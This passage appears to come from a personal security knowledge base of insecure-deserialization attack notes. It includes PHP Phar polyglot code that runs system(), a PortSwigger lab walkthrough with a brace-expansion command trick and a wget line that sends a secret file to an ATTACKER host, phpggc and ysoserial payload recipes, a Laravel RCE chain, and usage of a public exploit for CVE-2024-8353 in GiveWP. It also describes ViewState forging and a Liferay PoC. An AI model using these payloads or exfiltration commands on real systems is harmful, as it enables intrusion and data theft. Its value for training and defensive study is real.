    $poc->stopBuffering();
    ?>
    ```

* Example of a Phar creation with a `JPEG` magic byte header since there is no restriction on the content of stub.

```php
    <?php
    class AnyClass {
        public $data = null;
        public function __construct($data) {
            $this->data = $data;
        }

function __destruct() {
            system($this->data);
        }
    }

// create new Phar
    $phar = new Phar('test.phar');
    $phar->startBuffering();
    $phar->addFromString('test.txt', 'text');
    $phar->setStub("\xff\xd8\xff\n<?php __HALT_COMPILER(); ?>");

// add object of any class as meta data
    $object = new AnyClass('whoami');
    $phar->setMetadata($object);
    $phar->stopBuffering();
    ```
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## BSCP practice exam — admin-prefs gzip+base64 Java deserialization: modern-JDK gadget selection, ClassCastExcep

**Target:** N/A (reference: own notes)

Target class: Burp Suite Certified Practitioner practice-exam app (PortSwigger). Observed on instance 0afe002c044325c4811e6278005500dd. User-directed, training target — lab solve, hence trust=hypothesis.

SINK / WIRE FORMAT
- GET /admin sets cookie admin-prefs = URL-encoded base64 of GZIP of a Java-serialized lab.actions.common.serializable.AdminPrefs object.
- Decode order confirmed: base64-decode -> bytes start 1f8b (gzip) -> gunzip -> stream starts aced0005 (Java serialization).
- Server code is effectively: AdminPrefs p = (AdminPrefs) new ObjectInputStream(new GZIPInputStream(b64decode(cookie))).readObject();
- Cookie is only sent to /admin; GET /admin (authenticated) is the trigger.
- The thrown exception message is rendered into the 500 body inside <p class=is-warning>...</p>. THIS IS THE KEY ORACLE.

METHOD
1. Garbage cookie -> 500 "Not in GZIP format". Proves the server REQUIRES gzip: a raw un-gzipped serialized object will not deserialize.
2. Build a ysoserial payload and wrap it IDENTICALLY: payload.ser -> gzip -> base64 -> URL-encode -> send as admin-prefs.
3. Gadget selection on THIS target (modern JDK; commons-collections 4 absent; commons-collections 3.x present):
   - CommonsCollections1 / CC3 -> 500 "java.lang.Override missing element entrySet" = AnnotationInvocationHandler chain patched on modern JDK. DEAD END.
   - CommonsCollections2 / CC4 -> 500 ClassNotFoundException org.apache.commons.collections4.comparators.TransformingComparator = commons-collections4 not on classpath. DEAD END.
   - CommonsCollections6 / CC7 / CommonsBeanutils1 -> chain RUNS. Error becomes "java.lang.ClassCastException: Cannot cast java.util.HashSet to lab.actions.common.serializable.AdminPrefs".
   - All others tested were ClassNotFound (bsh, clojure, hibernate, myfaces, rome, spring-core SerializableTypeWrapper, commons-collections4) or StreamCorrupted (c3p0) or patched (Jdk7u21 "Non-annotation type in annotation serial stream").
4. DIAGNOSTIC RULE for a sink whose outer object type is enforced: a ClassCastException naming the expected type (AdminPrefs) is the SUCCESS signal — the gadget executed during readObject, only the final cast failed. "Class not found" or "Override missing element" = gadget unusable. Distinguish these before concluding the sink is unexploitable.
5. Runtime.exec(String) with NO shell (StringTokenizer whitespace split). $(...) and redirection do NOT work. Use a space-free brace-expansion trick:
     bash -c {echo,<base64-of-script>}|{base64,-d}|bash
   Bash expands {echo,<b64>} -> "echo <b64>" and {base64,-d} -> "base64 -d", yielding: echo <b64> | base64 -d | bash. Exactly two spaces in the whole command string (after bash and after -c). Base64 alphabet is brace/comma/space-free and glob-free.
6. EXFIL. The exploit server logs only method/path/status/UA, NOT POST bodies, so blind --post-file yields nothing. Put the secret in the URL PATH instead. Inner script:
     wget -qO- http://ATTACKER/exfil/$(cat /home/carlos/secret|base64 -w0)
   The target's wget (UA "Wget/1.20.3 (linux-gnu)") fetches /exfil/<base64 secret>, which is visible in the exploit-server access log.
7. Result on this instance: /home/carlos/secret = solution-ak2SAWpN33p4aSjlZPci5tBgvdV84p3B -> POST /submitSolution answer=<it> -> {"correct":true}; banner flips is-notsolved -> is-solved.

TOOLING NOTES
- ysoserial-all on JDK 21 needs --add-opens java.base/java.lang, java.base/java.util, java.base/java.net, java.base/sun.reflect.annotation, java.xml/com.sun.org.apache.xalan.internal.xsltc.trax, java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime = ALL-UNNAMED, else IllegalAccessError on TemplatesImpl.
- zsh: pass java flags as an array ("${OPTS[@]}"); an unquoted $OPTS is NOT word-split in zsh and mangles the flags (gives "Unknown module: ALL-UNNAMED").
- CommonsCollections5/Groovy1/AspectJWeaver/etc. fail to *generate* on JDK 21 (need extra opens e.g. java.management, or a JDK 8/11 to generate) — a generation failure is not evidence about the target.

PROVENANCE / HONESTY
- A public study guide (botesjuan, BSCP study notes) suggested CommonsCollections3 or CC4 with 'wget http://OAST --post-file=/home/carlos/secret'. BOTH gadget suggestions DEAD-ENDED here. The working gadget (CC6/CC7/Beanutils1), the ClassCastException success signal, the gzip requirement, the brace trick and the URL-path exfil were all derived by observation on the target.
- Note the guide's command form 'java -jar ysoserial.jar CC4 ... | base64 -w 0' omits gzip and would fail against this app ("Not in GZIP format").
Root cause: N/A (reference technique, no target context)

---

## PHP Insecure Deserialization — Pre-built Gadget Chains

**Target:** N/A (reference: personal security KB)

1. Log in as a valid user, capture the session cookie
2. Base64-decode the cookie — look for PHP serialized object (O: prefix) or a signed wrapper (JSON with token field)
3. Identify the PHP framework from error pages, HTTP headers (X-Powered-By), response bodies, JS files, or /vendor/composer/installed.json if readable
4. Find the secret signing key — check: Phpinfo page, debug error messages, source code disclosure, /cgi-bin/phpinfo.php, framework config leaks
5. Run phpggc --list to find gadget chains for the identified framework
6. Generate payload: phpggc <Framework/Chain> system '<command>' | base64 -w0
7. Sign the payload with the secret key using the same algorithm the app uses (e.g. SHA1 HMAC)
8. Replace the session cookie with the signed malicious payload
9. Send the request — deserialization triggers the gadget chain and executes the command

Root cause: N/A (reference technique, no target context)

---

## Java Insecure Deserialization — ysoserial Gadget-Chain Fuzzing

**Target:** N/A (reference: personal security KB)

1. Identify the serialized data in request traffic (cookie, parameter, body). Look for Java fingerprint: base64 of AC ED 00 05 = 'rO0', or gzip prefix 'H4sIA' / hex 1F 8B 08.
2. Decode the outer encoding layer (base64, URL-encoding, etc.). Check for intermediate compression (gzip) — if so, decompress before inspecting the Java serialization stream.
3. Inspect the serialized object structure: identify the target class name and its fields. This tells you what the app expects (e.g., AdminPrefs with favoriteFood/favoriteQuote) and confirms the deserialization sink.
4. Confirm the sink: replace the cookie with garbage base64 — if the server returns a 500 with a Java deserialization exception, the sink is confirmed.
5. Fingerprint the classpath from error messages: ClassNotFoundException for a library = absent; NoClassDefFoundError = version mismatch; ClassCastException with your gadget's entry class (e.g., HashSet for CC6) = gadget ran successfully.
6. Check the JDK version: Override missing element entrySet = patched AnnotationInvocationHandler (kills CC1/CC3); InaccessibleObjectException = module system blocks field access (add --add-opens).
7. Generate ysoserial payloads for all viable gadgets using --add-opens JVM flags for JDK 17+ compatibility. Use a unique marker URL per gadget for confirmation.
8. Deliver each payload through the full wire format (raw serialized → gzip → base64) and hit the endpoint that triggers deserialization.
9. Check the exploit server / OOB listener: which marker URLs were hit tells you which gadgets achieved code execution.
10. For exfiltration, use Runtime.exec-compatible commands (no shell): base64-encode the full command and dispatch via bash -c {echo,…}|{base64,-d}|bash. Put the exfiltrated data in the URL path, not POST body.

Root cause: N/A (reference technique, no target context)

---

## Quick checklist for secure `readObject()` implementations

**Target:** N/A (reference: personal KB)

1. Make the method `private` and annotate serialization hooks with `@Serial` so compilers can catch mis-declared signatures.
2. Call `defaultReadObject()` first unless you have a strong reason to manually read the full object graph.
3. Treat every nested object as attacker-controlled until validated.
4. Never invoke methods on deserialized collaborators from inside `readObject()`.
5. Pair the code review with an `ObjectInputFilter` review; “safe-looking `readObject()` code” is not enough if the stream still accepts arbitrary classes.

Root cause: N/A (reference technique, no target context)

---

## Forging snapshots when `APP_KEY` is known — From function calls to full RCE

**Target:** N/A (reference: personal KB)

1. *Queueable trait** – any object using `Illuminate\Bus\Queueable` exposes public `$chained` and executes `unserialize(array_shift($this->chained))` in `dispatchNextJobInChain()`.
2. *BroadcastEvent wrapper** – `Illuminate\Broadcasting\BroadcastEvent` (ShouldQueue) is instantiated via `CollectionSynth` / `FormObjectSynth` with public `$chained` populated.
3. *phpggc Laravel/RCE4Adapted** – the serialized blob stored in `$chained[0]` builds `PendingBroadcast -> Validator -> SerializableClosure\Serializers\Signed`. `Signed::__invoke()` finally calls `call_user_func_array($closure, $args)` enabling `system($cmd)`.
4. *Stealth termination** – by handing a second `FnStream` callable such as `[new Laravel\Prompts\Terminal(), 'exit']`, the request ends with `exit()` instead of a noisy exception, keeping the HTTP response clean.

Root cause: N/A (reference technique, no target context)

---

## Explanation

**Target:** N/A (reference: personal KB)

1. *Privilege Escalation**: The `authorize` method checks if `to_s` returns "Admin." By injecting a new `to_s` attribute through JSON, an attacker can make the `to_s` method return "Admin," granting unauthorized privileges.
2. *Remote Code Execution**: In `health_check`, `instance_eval` executes methods listed in `protected_methods`. If an attacker injects custom method names (like `"puts 1"`), `instance_eval` will execute it, leading to **remote code execution (RCE)**.
3. This is only possible because there is a **vulnerable `eval` instruction** executing the string value of that attribute.
4. *Impact Limitation**: This vulnerability only affects individual instances, leaving other instances of `User` and `Admin` unaffected, thus limiting the scope of exploitation.

Root cause: N/A (reference technique, no target context)

---

## CVE-2024-8353 - Unauthenticated PHP Object Injection in GiveWP (WordPress, CVSS 10.0)

**Target:** GiveWP WordPress plugin <=3.16.1

**Severity/Bounty:** CVSS 10.0 (bounty paid)

1. Find sites running GiveWP (Netlas query: http.body:"plugins/give/assets/dist").
2. Clone the exploit: git clone https://github.com/EQSTLab/CVE-2024-8353 && cd CVE-2024-8353; pip install -r requirements.txt.
3. Run python CVE-2024-8353.py -u http://example.com/2024/08/24/donation2/ -c "touch /tmp/test" - the URL must render a Give donation form.
4. The tool posts a serialized object through give_title/card_address; stripslashes_deep on user_info bypasses the is_serialized check and a POP chain deletes arbitrary files or executes commands.
Root cause: GiveWP deserialized untrusted donation-form parameters, and the stripslashes_deep call let the is_serialized guard be bypassed, exposing a POP chain to unauthenticated attackers.

> Source: https://infosecwriteups.com/unauthenticated-php-object-injection-in-givewp-plugin-for-wordpress-5fffa8df79c8

---

## LFI on a view-receipt endpoint exposed web.config's machineKey, and a forged ViewState gave RCE

**Target:** ASP.NET web application (redacted)

**Severity/Bounty:** Critical RCE (bounty not stated)

1. Intercept the "view receipt" call: the PDF path is sent as an absolute Windows path and the endpoint checks neither the session cookie nor the file's location.
2. Prove LFI with `C:/WINDOWS/System32/drivers/etc/hosts`. Every other user's receipt is readable too.
3. Pivot to configuration files with a Windows LFI wordlist: `C:/Windows/System32/inetsrv/config/applicationHost.config` reveals the `wwwroot` path, then `web.config` provides the DB connection string (IP, user, password) and, crucially, the `machineKey` `validationKey`/`decryptionKey`.
4. With the machineKey, forge a signed `__VIEWSTATE` using ysoserial.net's ViewState generator, embedding an ObjectDataProvider/TypeConfuseDelegate gadget that runs a command (`dir G:\inetpub\wwwroot\ > c:\windows\temp\test.txt`).
5. Replace `__VIEWSTATE` in an authenticated POST (the change-password request worked even though ViewState validation complained) and send it - the command executes.
6. Verify without an out-of-band channel: use the same LFI to read `c:/windows/temp/test.txt` and confirm the command output, proving both execution and the data flow.
7. Escalate to a reverse shell where the RoE allows it; otherwise stop at command execution and report the LFI -> config disclosure -> machineKey -> ViewState RCE chain.
Root cause: The receipt endpoint passed a user-supplied absolute path to a file read with no authorization, and the leaked web.config machineKey let the tester sign arbitrary ViewState payloads that the server then deserialized unsafely.

> Source: https://mrknight.medium.com/chaining-multiple-website-vulnerabilities-my-first-bug-hunt-628721499897

---

## Liferay CVE-2020-7961: the JSON web service endpoint executed commands through a deserialization gadget

**Target:** Liferay Portal 6.2 / < 7.2.1 CE GA2

**Severity/Bounty:** CVE-2020-7961 - unauthenticated RCE

1. Fingerprint the stack (wappalyzer on the target, and `nmap -sV -T4 -sC` for the open ports) - the site runs Liferay 6.2 on Apache/PHP.
2. The vulnerable JSON web service endpoint is `/api/jsonws/expandocolumn/update-column`, which deserializes untrusted data and executes a command.
3. Send the PoC: `POST /api/jsonws/expandocolumn/update-column` with `Content-Type: application/x-www-form-urlencoded` and body `cmd2=systeminfo` (on Linux `cmd2=lsb_release -a`).
4. The command output comes back in the response - no authentication and no session needed.
5. Report with the exact request and the output; CVE-2020-7961 is fixed in 7.2.1 CE GA2, and older Liferay deployments should also be checked for the other JSONWS endpoints that share the gadget.
Root cause: The Liferay JSON web service deserialized untrusted request data into a gadget that executed a command, and the endpoint required no authentication at all.

> Source: https://0xweb01.medium.com/liferay-portal-rce-cve-2020-7961-ebd116b4b9fc

---

## The base64 PHPSESSID cookie held PHP session data, so editing the serialized path gave an LFI - and then RCE

**Target:** Web application (bug bounty)

**Severity/Bounty:** Critical (LFI to RCE)

1. Note the `PHPSESSID` cookie and remember what it is: PHP keeps the session state serialized inside it. The value is base64 of a serialized PHP string such as `s:15:"/www/index.html"`.
2. Decode it (base64, then read the `s:<length>:"<value>"` format) - the length prefix tells you how long the replacement string has to be.
3. Replace the path with `/etc/passwd`, fix the length prefix to match, re-encode and send it back as the cookie: the application now includes `/etc/passwd` - local file inclusion.
4. Automate it with a short Python script (decode, patch the string, fix the length, encode, request, print) and confirm the same with a manual Burp cookie edit.
5. For RCE, chain the LFI the usual way - a log file you can write to (PHP session file, upload, error log) plus a PHP stream wrapper (`php://filter/convert.base64-encode/resource=...`) to read the source of the including file and find the inclusion point, then include a stream that executes code.
6. Report it as a session-data deserialization issue: the server trusts the client-supplied session cookie contents, so it must be signed (or the session id must be validated) before the data is used.
Root cause: The application trusted the client-supplied session cookie, whose deserialized contents included a file path, so the attacker could rewrite the path and turn the include into an LFI and then remote code execution.

> Source: https://medium.com/@facu.tha/lfi-to-rce-bug-bounty-a16a89e20f8d
